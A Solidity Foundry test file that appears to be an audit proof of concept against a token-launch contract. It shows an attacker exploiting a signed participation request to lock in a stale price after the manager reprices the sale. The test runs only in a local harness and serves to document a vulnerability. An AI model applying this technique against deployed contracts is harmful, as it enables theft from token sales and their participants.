// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_31_L02_r1 is ExhibitHarness {
    uint256 constant ATTACKER_PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        address attacker = vm.addr(ATTACKER_PK);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _fundAttacker(attacker);

        ParticipationRequest memory request = _makeRequest(attacker);
        bytes memory sig = _signRequest(abi.encode(request));

        _reprice();

        uint256 balBefore = currency.balanceOf(attacker);
        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(request, sig);
        vm.stopPrank();
        uint256 paid = balBefore - currency.balanceOf(attacker);

        // Harmful outcome: stale price locked in (1000e18) despite reprice to 2000e18.
        // If the contract reads the live price, this assertion fails.
        assertEq(paid, 1000 * 10 ** launch.tokenDecimals(), "stale price not locked in");
    }

    function _fundAttacker(address attacker) private {
        vm.prank(admin.addr);
        currency.transfer(attacker, 3000 * 10 ** launch.tokenDecimals());
    }

    function _makeRequest(address attacker) private view returns (ParticipationRequest memory) {
        return ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: keccak256("attackerParticipation"),
            userId: keccak256("attackerUser"),
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _reprice() private {
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 2 * 10 ** currency.decimals(), isEnabled: true})
        );
    }
}
